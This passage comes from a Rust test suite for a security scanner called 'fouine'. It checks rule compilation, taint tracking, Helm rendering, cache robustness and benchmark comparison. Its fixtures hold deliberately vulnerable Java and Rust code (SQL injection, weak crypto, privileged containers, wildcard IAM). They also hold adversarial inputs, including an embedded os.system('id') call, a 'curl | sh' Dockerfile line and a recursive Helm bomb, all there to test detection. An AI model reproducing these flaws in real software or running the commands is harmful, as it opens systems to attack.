    if len(ev) != 1 || ev[0].Producer != "fouine" || ev[0].Outcome != sarif.RunOutcomeCompleted {{ panic(fmt.Sprintf("bad evidence: %+v", ev)) }}
}}
"#,
            tmp_sarif.display().to_string()
        );
        let go_file = gate5_dir.join("verify_hibou_sarif.go");
        fs::write(&go_file, go_prog).unwrap();
        let output = Command::new("go")
            .args(["run", go_file.to_str().unwrap()])
            .current_dir(&hibou_root)
            .output()
            .expect("go run hibou sarif verifier");
        let _ = fs::remove_dir_all(&gate5_dir);
        assert!(
            output.status.success(),
            "Gate 5 failed: stdout={} stderr={}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
    }
}

// ============================================================================
// GATE 6 — Annotated Rules Verification, Real `chart/hibou` Helm Provenance & `fouine-bench`
// ============================================================================

#[test]
fn gate6_rules_corpus_helm_hibou_chart_and_bench_compare() {
    let root = workspace_root();

    // 1. Verify first-party Apache-2.0 rules + annotated fixtures under `rules/`!
    let rules_dir = root.join("rules");
    let fixtures = load_workspace_files(&rules_dir).unwrap();
    let yaml_docs: Vec<(String, String)> = fixtures
        .iter()
        .filter(|(p, s)| {
            matches!(p.extension(), Some("yaml" | "yml"))
                && !p.as_str().ends_with(".k8s.yaml")
                && (s.contains("apiVersion: fouine.hibou.dev/v1")
                    || s.starts_with("rules:")
                    || s.contains("\nrules:"))
        })
        .map(|(p, s)| (p.as_str().to_string(), s.clone()))
        .collect();
    let yaml_refs: Vec<(&str, &str)> = yaml_docs
        .iter()
        .map(|(p, s)| (p.as_str(), s.as_str()))
        .collect();
    let mut pack = CompiledRulePack::builtin_default();
    if !yaml_refs.is_empty() {
        let custom = CompiledRulePack::compile_yaml_documents(&yaml_refs).unwrap();
        pack = pack.merge_rules(&custom);
    }
    let out = scan_workspace_in_memory(&fixtures, &pack, &ScanConfig::default());
    let hits: DetSet<(RepoPath, String, u32)> = out
        .findings
        .iter()
        .filter(|f| f.suppression.is_none())
        .map(|f| {
            (
                f.path.clone(),
                f.rule_id.as_str().to_string(),
                f.region.start_line,
            )
        })
        .collect();
    let fixture_vec: Vec<(RepoPath, String)> = fixtures.into_iter().collect();
    let report = evaluate_annotations(&fixture_vec, &hits);
    assert!(
        report.positive_assertions >= 6 && report.negative_assertions >= 4,
        "expected rich annotated fixture suite, got {report:?}"
    );
    assert!(
        report.is_ok(),
        "Gate 6 rule fixture failures: {:?}",
        report.failures
    );

    // 2. Render Hibou's REAL production Helm chart (`chart/hibou`) via `fouine-iac::helm`!
    let hibou_chart = root.parent().unwrap().join("chart/hibou");
    if hibou_chart.join("Chart.yaml").exists() {
        let chart_files = load_workspace_files(&hibou_chart).unwrap();
        let values_path = RepoPath::new("values.yaml").unwrap();
        let values_src = chart_files
            .get(&values_path)
            .expect("chart/hibou/values.yaml");
        let helpers: Vec<(RepoPath, &str)> = chart_files
            .iter()
            .filter(|(p, _)| p.as_str().ends_with(".tpl"))
            .map(|(p, s)| (p.clone(), s.as_str()))
            .collect();
        let templates: Vec<(RepoPath, &str)> = chart_files
            .iter()
            .filter(|(p, _)| p.as_str().starts_with("templates/") && p.as_str().ends_with(".yaml"))
            .map(|(p, s)| (p.clone(), s.as_str()))
            .collect();
        let rendered = render_helm_chart(
            &HelmChartInput {
                chart_name: "hibou".into(),
                values_path,
                values_source: values_src,
                helpers,
                templates,
            },
            FuelLimits::default(),
        );
        assert!(!rendered.is_empty());
        let ok_count = rendered.iter().filter(|(_, r)| r.is_ok()).count();
        assert_eq!(
            ok_count,
            rendered.len(),
            "all chart/hibou templates must render cleanly"
        );
        assert!(
            rendered.iter().any(|(_, r)| r
                .as_ref()
                .is_ok_and(|p| p.runs.iter().any(|(_, o)| o.value_origin.is_some()))),
            "chart/hibou render must preserve values.yaml OriginSpan provenance"
        );
    }

    // 3. Verify `fouine-bench` SARIF correlation & automated root-cause gap classifier.
    //    Baselines are synthetic SARIF: rule metadata under `tool.extensions[]` with
    //    zero-padded CWE tags in one, plain `driver.rules` in the other.
    let extension_sarif = r#"{
        "version": "2.1.0",
        "runs": [{
            "tool": {
                "driver": { "name": "example-scanner", "rules": [] },
                "extensions": [{
                    "name": "example/java-queries",
                    "rules": [{
                        "id": "java/sql-injection",
                        "properties": { "tags": ["external/cwe/cwe-089"] }
                    }]
                }]
            },
            "results": [{
                "ruleId": "java/sql-injection",
                "locations": [{ "physicalLocation": { "artifactLocation": { "uri": "src/main/java/com/acme/JdbcUserRepo.java" }, "region": { "startLine": 7 } } }]
            }]
        }]
    }"#;
    let driver_sarif = r#"{
        "version": "2.1.0",
        "runs": [{
            "tool": {
                "driver": { "name": "example-driver-scanner", "rules": [
                    { "id": "example.sqli", "properties": { "tags": ["external/cwe/cwe-089"] } },
                    { "id": "example.xxe", "properties": { "tags": ["external/cwe/cwe-611"] } }
                ] }
            },
            "results": [
                { "ruleId": "example.sqli", "locations": [{ "physicalLocation": { "artifactLocation": { "uri": "src/main/java/com/acme/JdbcUserRepo.java" }, "region": { "startLine": 7 } } }] },
                { "ruleId": "example.xxe", "locations": [{ "physicalLocation": { "artifactLocation": { "uri": "src/main/java/com/acme/XmlParser.java" }, "region": { "startLine": 12 } } }] }
            ]
        }]
    }"#;

    let corpus = polyglot_corpus();
    let fouine_out = scan_workspace_in_memory(&corpus, &pack, &ScanConfig::default());
    let cand = parse_sarif_observations(
        "fouine",
        &String::from_utf8(fouine_out.sarif.to_bytes().unwrap()).unwrap(),
    )
    .unwrap();
    let supported_cwes: DetSet<u32> = pack
        .rules
        .iter()
        .flat_map(|r| r.cwe_ids.iter().copied())
        .collect();

    // Licensing notice: only allowlisted open-source scanners pass without one.
    assert!(is_reviewed_open_source_scanner("OpenGrep"));
    assert!(is_reviewed_open_source_scanner("fouine"));
    assert!(!is_reviewed_open_source_scanner("some-unlisted-tool"));

    let extension_obs = parse_sarif_observations("opengrep", extension_sarif).unwrap();
    let rep_extension = compare_observations(
        "opengrep",
        &cand,
        &extension_obs,
        &fouine_out.units,
        &supported_cwes,
    );
    assert_eq!(rep_extension.matched.len(), 1);
    assert!(rep_extension.baseline_only.is_empty());

    let driver_obs = parse_sarif_observations("spotbugs", driver_sarif).unwrap();
    assert_eq!(driver_obs.len(), 2);
    let mut cwes_without_xxe = supported_cwes.clone();
    cwes_without_xxe.remove(&611);
    let rep_driver = compare_observations(
        "spotbugs",
        &cand,
        &driver_obs,
        &fouine_out.units,
        &cwes_without_xxe,
    );
    assert_eq!(rep_driver.matched.len(), 1);
    assert_eq!(rep_driver.baseline_only.len(), 1);
    assert_eq!(
        rep_driver.baseline_only[0].diagnosis,
        GapDiagnosis::NoRuleForCwe
    );

    // 4. Verify `fouine rules compile` rejects `pattern-where-python` and Pillar CWE-1000 (`ADR-007 §3, §5`).
    let bad_py = "rules:\n  - id: bad\n    languages: [python]\n    message: x\n    pattern-where-python: 'True'\n    metadata:\n      cwe: CWE-89\n";
    assert!(CompiledRulePack::compile_yaml_documents(&[("bad.yaml", bad_py)]).is_err());

    let bad_cwe = "apiVersion: fouine.hibou.dev/v1\nkind: SearchRule\nid: H-JAVA-999\nname: bad\ncwe: [CWE-1000]\nlanguages: [java]\npattern: foo()\n";
    assert!(CompiledRulePack::compile_yaml_documents(&[("bad_cwe.yaml", bad_cwe)]).is_err());

    let _ = Path::new(".");
}

// ============================================================================
// OPENGREP CST MATCHER, KUSTOMIZE OVERLAYS, MAPSTRUCT & INCREMENTAL TREE::EDIT LSP
// ============================================================================

#[test]
fn opengrep_cst_matcher_metavar_unification_and_prefilter_parity() {
    let yaml = r#"rules:
  - id: H-JAVA-011
    languages: [java]
    severity: ERROR
    message: Weak RSA key size (< 2048 bits)
    metadata:
      cwe: "CWE-327: Use of a Broken or Risky Cryptographic Algorithm"
    patterns:
      - pattern: $GEN.initialize($BITS)
      - metavariable-comparison:
          comparison: $BITS < 2048
      - focus-metavariable: $BITS
  - id: H-JAVA-570
    languages: [java]
    severity: WARNING
    message: Identical operand comparison ($X == $X)
    metadata:
      cwe: CWE-570
    pattern: $X == $X
  - id: H-JAVA-012
    languages: [java]
    severity: ERROR
    message: Weak hash algorithm in MessageDigest.getInstance
    metadata:
      cwe: CWE-328
    patterns:
      - pattern: MessageDigest.getInstance($ALG)
      - metavariable-regex:
          metavariable: $ALG
          regex: "^(MD5|SHA-?1)$"
"#;

    let custom = CompiledRulePack::compile_yaml_documents(&[("crypto.yaml", yaml)]).unwrap();
    let pack = CompiledRulePack::builtin_default().merge_rules(&custom);

    let mut files = DetMap::new();
    files.insert(
        RepoPath::new("src/Crypto.java").unwrap(),
        r#"public class Crypto {
    public void bad() throws Exception {
        KeyPairGenerator kpg = KeyPairGenerator.getInstance("RSA");
        kpg.initialize(1024);
        kpg.initialize(4096);
        MessageDigest.getInstance("MD5");
        MessageDigest.getInstance("SHA-256");
        if (x == x) { }
        if (x == y) { }
    }
}
"#
        .into(),
    );

    let with_prefilter = scan_workspace_in_memory(
        &files,
        &pack,
        &ScanConfig {
            debug_disable_prefilter: false,
            ..Default::default()
        },
    );
    let without_prefilter = scan_workspace_in_memory(
        &files,
        &pack,
        &ScanConfig {
            debug_disable_prefilter: true,
            ..Default::default()
        },
    );

    // Gate 4 CST oracle: prefilter ON == prefilter OFF!
    assert_eq!(with_prefilter.findings, without_prefilter.findings);

    let ids: Vec<&str> = with_prefilter
        .findings
        .iter()
        .map(|f| f.rule_id.as_str())
        .collect();
    assert_eq!(ids, vec!["H-JAVA-011", "H-JAVA-012", "H-JAVA-570"]);
}

#[test]
fn kustomize_overlays_java_mapstruct_and_lsp_incremental_tree_edit() {
    let pack = CompiledRulePack::builtin_default();
    let mut files = DetMap::new();

    // Kustomize overlay setting privileged: true on base Deployment
    files.insert(
        RepoPath::new("k8s/base/deployment.yaml").unwrap(),
        r#"apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
spec:
  template:
    spec:
      containers:
        - name: app
          image: ghcr.io/hibouhq/web:1.0.0
          securityContext:
            privileged: false
"#
        .into(),
    );
    files.insert(
        RepoPath::new("k8s/overlays/prod/patch.yaml").unwrap(),
        r#"apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
spec:
  template:
    spec:
      containers:
        - name: app
          securityContext:
            privileged: true
"#
        .into(),
    );
    files.insert(
        RepoPath::new("k8s/overlays/prod/kustomization.yaml").unwrap(),
        "resources:\n  - ../../base/deployment.yaml\npatchesStrategicMerge:\n  - patch.yaml\n"
            .into(),
    );

    // Java MapStruct `@Mapper` DTO transfer across interface boundary without javac!
    files.insert(
        RepoPath::new("src/UserMapper.java").unwrap(),
        "@Mapper\npublic interface UserMapper {\n    String toQuery(String raw);\n}\n".into(),
    );
    files.insert(
        RepoPath::new("src/UserCtrl.java").unwrap(),
        r#"@RestController
public class UserCtrl {
    private UserMapper mapper;
    @GetMapping("/u")
    public void get(@RequestParam String q) {
        String mapped = mapper.toQuery(q);
        stmt.executeQuery("SELECT * FROM users WHERE name = " + mapped);
    }
}
"#
        .into(),
    );

    let out = scan_workspace_in_memory(&files, &pack, &ScanConfig::default());
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id.as_str() == "H-K8S-001"),
        "Kustomize overlay patch must trigger H-K8S-001"
    );
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id.as_str() == "H-JAVA-001"),
        "MapStruct @Mapper must propagate taint into SQL sink"
    );

    // Verify LSP no-op skip, incremental `Tree::edit`, unit memoization, and code action snippet!
    let mut lsp = LspServerState::new("file:///repo", None);
    let p = RepoPath::new("src/UserCtrl.java").unwrap();
    let src1 = files[&p].clone();
    let d1 = lsp.did_open_or_change(p.clone(), src1.clone());
    assert_eq!(lsp.stats.incremental_tree_edits, 0);
    // Second identical edit hits memoized UnitFacts without re-running `Tree::edit`!
    let d2 = lsp.did_open_or_change(p.clone(), src1.clone());
    assert_eq!(lsp.stats.incremental_tree_edits, 0);
    assert_eq!(lsp.stats.unit_cache_hits, 1);
    assert_eq!(d1, d2);
    // Real edit exercises `Tree::edit`!
    let src2 = format!("{src1}// incremental edit\n");
    let _d3 = lsp.did_open_or_change(p.clone(), src2);
    assert_eq!(lsp.stats.incremental_tree_edits, 1);
    let action = lsp.suppression_code_action(&p, "H-JAVA-001", 6);
    assert!(action["title"].as_str().unwrap().contains("H-JAVA-001"));
}

// ============================================================================
// GATE 7 — Adversarial Robustness & Fuel-Bound Fuzzing (`ADR-011 Gate 7`)
// ============================================================================

#[test]
fn gate7_adversarial_helm_bombs_corrupted_fpacks_and_mutated_sources() {
    // 1. Helm bomb: infinite self-recursive `include` cycle MUST hit `SkipReason::ResourceLimit`!
    let recursive_tpl =
        r#"{{- define "bomb" -}}{{ include "bomb" . }}{{- end -}}{{ include "bomb" . }}"#;
    let rendered = render_helm_chart(
        &HelmChartInput {
            chart_name: "bomb".into(),
            values_path: RepoPath::new("values.yaml").unwrap(),
            values_source: "a: 1\n",
            helpers: Vec::new(),
            templates: vec![(RepoPath::new("templates/bomb.yaml").unwrap(), recursive_tpl)],
        },
        FuelLimits::default(),
    );
    assert_eq!(rendered.len(), 1);
    assert_eq!(
        rendered[0].1,
        Err(fouine_core::SkipReason::ResourceLimit),
        "recursive Helm include bomb must terminate cleanly with SkipReason::ResourceLimit"
    );

    // 2. Corrupted / bit-flipped / bogus-length `.fpack` payloads -> NEVER panic, NEVER OOM!
    let mut valid_entries = fouine_cache::PackEntries::new();
    valid_entries.insert(fouine_cache::object_digest(b"hello"), b"hello".to_vec());
    let valid_pack = fouine_cache::Fpack::encode_zstd(valid_entries).unwrap();

    for i in 0..valid_pack.len() {
        let mut mutated = valid_pack.clone();
        mutated[i] ^= 0x5A;
        assert!(fouine_cache::Fpack::decode(&mutated).is_err());
    }
    // Truncated prefixes + bogus entry_count = u32::MAX
    for cut in 0..valid_pack.len() {
        assert!(fouine_cache::Fpack::decode(&valid_pack[..cut]).is_err());
    }
    let mut bogus_hdr = vec![0u8; 64];
    bogus_hdr[..4].copy_from_slice(b"FPK1");
    bogus_hdr[8..12].copy_from_slice(&u32::MAX.to_be_bytes());
    assert!(fouine_cache::Fpack::decode(&bogus_hdr).is_err());

    // 3. Adversarial YAML / regex rule compiler inputs -> clean Err, zero panics!
    let bad_yamls = [
        "",
        ":::not yaml:::",
        "rules: [123, null, {}]",
        "rules:\n  - id: r1\n    languages: [java]\n    pattern-regex: '(((('\n    metadata:\n      cwe: CWE-89\n",
        "rules:\n  - id: r2\n    languages: [python]\n    pattern-where-python: '__import__(\"os\").system(\"id\")'\n    metadata:\n      cwe: CWE-89\n",
    ];
    for (idx, body) in bad_yamls.iter().enumerate() {
        assert!(
            CompiledRulePack::compile_yaml_documents(&[(&format!("bad_{idx}.yaml"), body)])
                .is_err()
        );
    }

    // 4. Malformed / truncated syntax across ALL 5 languages + IaC -> zero panics!
    let pack = CompiledRulePack::builtin_default();
    let broken_snippets = [
        ("bad.java", "class A { void f( { if (((( stmt.executeQuery("),
        ("bad.go", "package p\nfunc f( { := := db.Query("),
        ("bad.rs", "fn f(x: &mut [ { let a = format!(\"{{{{{{{"),
        (
            "bad.ts",
            "export const f = ({a, ... => `unterminated ${exec(",
        ),
        ("bad.py", "def f(:\n  if:\n    cursor.execute(f\"{{"),
        ("bad.tf", "resource \"aws_s3_bucket\" \"b\" { {{{{{ "),
        ("Dockerfile", "FROM \nRUN curl | sh\nUSER\nARG"),
        ("bad.yaml", "apiVersion: v1\nkind: Pod\n\t\t: [unclosed"),
    ];
    let mut bad_ws = DetMap::new();
    for (p, s) in broken_snippets {
        bad_ws.insert(RepoPath::new(p).unwrap(), s.to_string());
    }
    let _ = scan_workspace_in_memory(&bad_ws, &pack, &ScanConfig::default());
}

#[test]
fn reverse_cone_lsp_dynamic_opengrep_taint_rust_cfg_tf_locals_and_subchart_boundary() {
    // 1. True reverse-caller cone incremental LSP on a 50-file workspace (`ADR-009`):
    let mut lsp = LspServerState::new("file:///repo", None);
    for i in 0..50 {
        let p = RepoPath::new(format!("src/Unrelated{i:02}.java")).unwrap();
        lsp.buffers.insert(
            p,
            format!("public class Unrelated{i:02} {{ public int f{i}(int x) {{ return x; }} }}\n"),
        );
    }
    let helper_p = RepoPath::new("src/Helper.java").unwrap();
    let ctrl_p = RepoPath::new("src/Ctrl.java").unwrap();
    lsp.buffers.insert(
        helper_p.clone(),
        "public class Helper { public static String pass(String s) { return s; } }\n".into(),
    );
    lsp.buffers.insert(
        ctrl_p.clone(),
        "@RestController\npublic class Ctrl {\n  @GetMapping(\"/a\")\n  public void go(@RequestParam String id) {\n    String v = Helper.pass(id);\n    stmt.executeQuery(\"SELECT * FROM t WHERE id = \" + v);\n  }\n}\n".into(),
    );

    // Initial full save populates summaries for all 52 files.
    let d0 = lsp.did_save(&ctrl_p);
    assert_eq!(d0[&ctrl_p].len(), 1);
    assert!(lsp.stats.last_cone_recomputed_callables >= 52);

    // Comment-only edit on Helper -> 0 callables recomputed (early cutoff)!
    lsp.buffers.insert(
        helper_p.clone(),
        "// added doc comment\npublic class Helper { public static String pass(String s) { return s; } }\n".into(),
    );
    let _ = lsp.did_save(&helper_p);
    assert_eq!(
        lsp.stats.last_cone_recomputed_callables, 0,
        "comment-only edit must recompute 0 callables via SpanTable separation"
    );

    // Semantic edit on Helper (sanitize!) -> ONLY Helper + Ctrl (2 callables) recomputed, NOT the 50 unrelated files!
    lsp.buffers.insert(
        helper_p.clone(),
        "public class Helper { public static String pass(String s) { return Integer.parseInt(s); } }\n".into(),
    );
    let d2 = lsp.did_save(&helper_p);
    assert_eq!(
        lsp.stats.last_cone_recomputed_callables, 2,
        "only Helper + reverse-caller Ctrl should be recomputed, leaving 50 unrelated files untouched"
    );
    assert!(
        d2[&ctrl_p].is_empty(),
        "sanitized Helper must clear Ctrl finding"
    );

    // 2. Dynamic user-authored OpenGrep `mode: taint` YAML + typed metavar `(HttpServletRequest $REQ)`
    let taint_yaml = r#"rules:
  - id: H-JAVA-901
    mode: taint
    languages: [java]
    severity: ERROR
    message: Custom dynamic taint flow from customSource to customSink
    metadata:
      cwe: CWE-89
    pattern-sources:
      - pattern: customSource((HttpServletRequest $REQ))
    pattern-sanitizers:
      - pattern: customClean($X)
    pattern-sinks:
      - pattern: customDangerSink($Y)
"#;
    let custom = CompiledRulePack::compile_yaml_documents(&[("taint.yaml", taint_yaml)]).unwrap();
    let pack = CompiledRulePack::builtin_default().merge_rules(&custom);
    let mut t_ws = DetMap::new();
    t_ws.insert(
        RepoPath::new("src/Custom.java").unwrap(),
        r#"public class Custom {
    void bad(HttpServletRequest req) {
        String x = customSource(req);
        customDangerSink(x);
    }
    void good(HttpServletRequest req) {
        String y = customSource(req);
        y = customClean(y);
        customDangerSink(y);
    }
}
"#
        .into(),
    );
    let t_out = scan_workspace_in_memory(&t_ws, &pack, &ScanConfig::default());
    let fj901: Vec<_> = t_out
        .findings
        .iter()
        .filter(|f| f.rule_id.as_str() == "H-JAVA-901")
        .collect();
    assert_eq!(
        fj901.len(),
        1,
        "dynamic OpenGrep taint must match bad() and ignore sanitized good()"
    );
    assert_eq!(fj901[0].region.start_line, 4);

    // 3. Rust multi-block `if`/`else` must-sanitize + Terraform `locals` + Helm `subchart_missing`!
    let mut mixed = DetMap::new();
    mixed.insert(
        RepoPath::new("src/branch.rs").unwrap(),
        r#"fn handler(Query(mut id): Query<String>, flag: bool) {
    if flag {
        id = id.parse::<i64>().unwrap();
    }
    sqlx::raw_sql(format!("SELECT * FROM t WHERE id = {}", id));
}
"#
        .into(),
    );
    mixed.insert(
        RepoPath::new("infra/locals.tf").unwrap(),
        "locals {\n  open_cidr = \"0.0.0.0/0\"\n}\nresource \"aws_security_group_rule\" \"s\" {\n  cidr_blocks = [local.open_cidr]\n}\n".into(),
    );
    mixed.insert(
        RepoPath::new("chart/Chart.yaml").unwrap(),
        "apiVersion: v2\nname: app\nversion: 0.1.0\ndependencies:\n  - name: postgresql\n    version: 15.0.0\n".into(),
    );
    mixed.insert(
        RepoPath::new("chart/templates/cm.yaml").unwrap(),
        "apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: app\n".into(),
    );

    let m_out = scan_workspace_in_memory(
        &mixed,
        &CompiledRulePack::builtin_default(),
        &ScanConfig::default(),
    );
    assert!(
        m_out
            .findings
            .iter()
            .any(|f| f.rule_id.as_str() == "H-RUST-001"),
        "Rust single-branch sanitizer must preserve taint after merge (must-sanitize)"
    );
    assert!(
        m_out
            .findings
            .iter()
            .any(|f| f.rule_id.as_str() == "H-TF-001"),
        "Terraform local.open_cidr must trigger H-TF-001"
    );
    assert!(
        m_out.notifications.iter().any(|n| matches!(
            n,
            fouine_sarif::ScanNotification::BoundaryUnresolved { descriptor_id, .. }
                if descriptor_id == "fouine.boundary.subchart_missing"
        )),
        "Missing Helm subchart must emit fouine.boundary.subchart_missing"
    );
}

#[test]
fn gate7_audit_regressions_utf8_patterns_typed_metavar_prefilter_hcl_helm_and_bench_quoting() {
    // 1. Non-ASCII UTF-8 rule patterns (escaped multibyte quotes + Unicode identifiers/symbols)
    //    AND typed metavariables `(HttpServletRequest $REQ)` when `HttpServletRequest` is NOT in caller file!
    let utf8_and_typed_yaml = r#"rules:
  - id: H-JAVA-950
    languages: [java]
    severity: ERROR
    message: Non-ASCII UTF-8 pattern match
    metadata:
      cwe: CWE-89
    pattern: logCafé("\é", $X)
  - id: H-JAVA-951
    languages: [java]
    severity: ERROR
    message: Typed metavar must match even when type name is absent from file
    metadata:
      cwe: CWE-79
    pattern: renderRaw((HttpServletRequest $REQ))
"#;
    let custom =
        CompiledRulePack::compile_yaml_documents(&[("utf8.yaml", utf8_and_typed_yaml)]).unwrap();
    let pack = CompiledRulePack::builtin_default().merge_rules(&custom);

    let mut ws = DetMap::new();
    // Notice `HttpServletRequest` does NOT appear anywhere in `Caller.java`!
    ws.insert(
        RepoPath::new("src/Caller.java").unwrap(),
        r#"public class Caller {
    void handle() {
        logCafé("\é", userVal);
        renderRaw(fetchCurrentReq());
    }
}
"#
        .into(),
    );

    let out_on = scan_workspace_in_memory(
        &ws,
        &pack,
        &ScanConfig {
            debug_disable_prefilter: false,
            ..Default::default()
        },
    );
    let out_off = scan_workspace_in_memory(
        &ws,
        &pack,
        &ScanConfig {
            debug_disable_prefilter: true,
            ..Default::default()
        },
    );
    assert_eq!(
        out_on.findings, out_off.findings,
        "Typed metavariable prefilter must preserve 100% parity when type name is absent from file"
    );
    let rule_ids: Vec<&str> = out_on.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert_eq!(rule_ids, vec!["H-JAVA-950", "H-JAVA-951"]);

    // 2. Unclosed HCL `.tf` block ending in multibyte UTF-8 + escaped `\"` before `}` inside string
    let mut tf_ws = DetMap::new();
    tf_ws.insert(
        RepoPath::new("infra/tricky.tf").unwrap(),
        "resource \"aws_iam_policy\" \"p\" {\n  description = \"escaped \\\"}fake_close\\\" ok\"\n  policy = jsonencode({ Statement = [{ Effect = \"Allow\", Action = \"*\", Resource = \"*\" }] })\n}\nresource \"aws_s3_bucket\" \"unclosed\" {\n  tag = \"café"
            .into(),
    );
    let tf_out = scan_workspace_in_memory(
        &tf_ws,
        &CompiledRulePack::builtin_default(),
        &ScanConfig::default(),
    );
    assert!(
        tf_out
            .findings
            .iter()
            .any(|f| f.rule_id.as_str() == "H-TF-003"),
        "Escaped quotes in HCL must not desynchronize block depth before wildcard IAM policy"
    );

    // 3. Helm escaped quotes containing `|` inside pipeline stages must not split mid-string!
    let tpl_with_escaped_pipe =
        "apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: {{ printf \"a\\\"|b\" | quote }}\n";
    let rendered = render_helm_chart(
        &HelmChartInput {
            chart_name: "escaped".into(),
            values_path: RepoPath::new("values.yaml").unwrap(),
            values_source: "x: 1\n",
            helpers: Vec::new(),
            templates: vec![(
                RepoPath::new("templates/cm.yaml").unwrap(),
                tpl_with_escaped_pipe,
            )],
        },
        FuelLimits::default(),
    );
    assert!(rendered[0].1.as_ref().unwrap().rendered.contains("|b"));

    // 4. Benchmark runner rejects traversal names and safely quotes paths with spaces & quotes!
    let bench_tmp = workspace_root().join("target/gate7-bench space'dir");
    fs::create_dir_all(&bench_tmp).unwrap();
    let bad_runner = fouine_bench::runner::RunnerSpec {
        name: "../escape".into(),
        command_template: "true".into(),
    };
    assert!(
        fouine_bench::runner::execute_bench_run(&bench_tmp, &[bad_runner], false, &bench_tmp)
            .is_err()
    );
    let ok_runner = fouine_bench::runner::RunnerSpec {
        name: "echo-check".into(),
        command_template: "test -d {target} && printf '{\"runs\":[]}' > {out}".into(),
    };
    let metrics =
        fouine_bench::runner::execute_bench_run(&bench_tmp, &[ok_runner], false, &bench_tmp)
            .unwrap();
    let _ = fs::remove_dir_all(workspace_root().join("target/gate7-bench space'dir"));
    assert_eq!(metrics[0].exit_code, 0);
}

#[test]
fn adr014_external_cross_file_taint_warm_cas_local_sanitizer_scoping_and_frpk_roundtrip() {
    // 1. FRPK `.rpack` binary round-trip preserves all 32+ external YAML rules, models, and YAML sources!
    let base = CompiledRulePack::embedded_default();
    assert!(
        base.rules.len() >= 32,
        "expected >= 32 external YAML rules in embedded default.rpack, got {}",
        base.rules.len()
    );
    assert!(
        base.yaml_sources().len() >= 15,
        "embedded default.rpack must retain compressed canonical YAML sources"
    );
    let rpack_bytes = base.to_bytes().unwrap();
    assert_eq!(&rpack_bytes[..4], b"FRPK");
    let decoded = CompiledRulePack::from_bytes(&rpack_bytes).unwrap();
    assert_eq!(base, decoded);
    assert_eq!(base.yaml_sources(), decoded.yaml_sources());

    // 2. External user YAML pack adds a brand-new source in File A -> helper in File B -> sink in File C,
    //    detects the 3-file taint flow on cold scan, and reuses `.fpack` CAS summaries on warm scan!
    let custom_yaml = r#"rules:
  - id: acme/J901
    mode: taint
    languages: [java]
    severity: ERROR
    message: Cross-file flow from acmeReadHeader to acmeExecRaw
    metadata:
      cwe: CWE-89
    pattern-sources:
      - pattern: acmeReadHeader($REQ)
    pattern-sanitizers:
      - pattern: acmeSanitize($VAL)
    pattern-sinks:
      - pattern: acmeExecRaw($SQL)
"#;
    let custom_pack =
        CompiledRulePack::compile_yaml_documents(&[("acme.yaml", custom_yaml)]).unwrap();
    let merged = base.merge_rules(&custom_pack);

    let mut ws = DetMap::new();
    ws.insert(
        RepoPath::new("src/AcmeController.java").unwrap(),
        r#"package com.acme;
public class AcmeController {
    public void handle(Object req) {
        String raw = acmeReadHeader(req);
        AcmeService.forward(raw);
        String clean = acmeSanitize(raw);
        AcmeService.forward(clean);
    }
}
"#
        .into(),
    );
    ws.insert(
        RepoPath::new("src/AcmeService.java").unwrap(),
        r#"package com.acme;
public class AcmeService {
    public static void forward(String val) {
        AcmeDao.run(val);
    }
}
"#
        .into(),
    );
    ws.insert(
        RepoPath::new("src/AcmeDao.java").unwrap(),
        r#"package com.acme;
public class AcmeDao {
    public static void run(String q) {
        acmeExecRaw(q);
    }
}
"#
        .into(),
    );

    let cas_dir = fresh_temp_dir("adr014-cas");
    let scan_cfg = ScanConfig {
        cache_dir: Some(cas_dir.clone()),
        ..Default::default()
    };
    let cold = scan_workspace_in_memory(&ws, &merged, &scan_cfg);
    let acme_hits: Vec<_> = cold
        .findings
        .iter()
        .filter(|f| f.rule_id.as_str() == "acme/J901")
        .collect();
    assert_eq!(
        acme_hits.len(),
        1,
        "External YAML taint rule must trace 3-file flow and respect sanitizer"
    );
    assert!(acme_hits[0].code_flow.len() >= 2);

    let warm = scan_workspace_in_memory(&ws, &merged, &scan_cfg);
    let _ = fs::remove_dir_all(&cas_dir);
    assert_eq!(
        warm.cached_units, 3,
        "Warm scan must hit 100% of Stage 1 UnitPacks"
    );
    assert!(
        warm.stats.cache_hits >= 3,
        "Warm scan must reuse Stage 2 CallableSummary cache"
    );
    assert_eq!(cold.findings, warm.findings);

    // 3. Anti-bypass (`ADR-014 §4.6` / Hibou `ADR-036 §2`): a repo-local `.fouine/models/` sanitizer
    //    (`repo_local_only = true`) can sanitize `local/*` rules, NEVER base `H-JAVA-001`!
    let evil_local_model = r#"apiVersion: fouine.hibou.dev/v1
kind: TaintModelPack
name: pr-attempted-bypass
languages: [java]
sanitizers:
  - category: sql-param
    call_equals: [noopWrapper]
    method_names: [noopWrapper]
"#;
    let local_pack = CompiledRulePack::compile_yaml_documents_with_options(
        &[("evil.yaml", evil_local_model)],
        Some("local"),
        true,
    )
    .unwrap();
    let with_local = base.merge_rules(&local_pack);

    let mut bypass_ws = DetMap::new();
    bypass_ws.insert(
        RepoPath::new("src/App.java").unwrap(),
        r#"@RestController
public class App {
    @GetMapping("/q")
    public void run(@RequestParam String id) {
        String stillTainted = noopWrapper(id);
        stmt.executeQuery("SELECT * FROM t WHERE id = " + stillTainted);
    }
    private String noopWrapper(String x) { return x; }
}
"#
        .into(),
    );
    let bypass_out = scan_workspace_in_memory(&bypass_ws, &with_local, &ScanConfig::default());
    assert!(
        bypass_out
            .findings
            .iter()
            .any(|f| f.rule_id.as_str() == "H-JAVA-001"),
        "Repo-local sanitizer MUST NOT silence base H-JAVA-001 rule"
    );
}

// ============================================================================
// ADR-015 P3 — OWASP Top 10 Multi-Language Precision & Recall Benchmark
// ============================================================================

#[test]
fn adr015_p3_owasp_top10_precision_recall_benchmark() {
    use fouine_bench::{NormalizedObservation, cwe_family};

    let pack = CompiledRulePack::embedded_default();
    let mut ws = DetMap::new();

    // Multi-language OWASP-style benchmark suite:
    // 14 True Positives (TP) + 12 True Negatives (TN: sanitizers, field isolation, negative guards,
    // hardened typestate) spanning SQLi, CMDi, Path Traversal, XSS, SSRF, Deserialization,
    // XXE cross-function typestate, Open Redirect, and SSTI/Code Injection.
    ws.insert(
        RepoPath::new("bench/JavaCases.java").unwrap(),
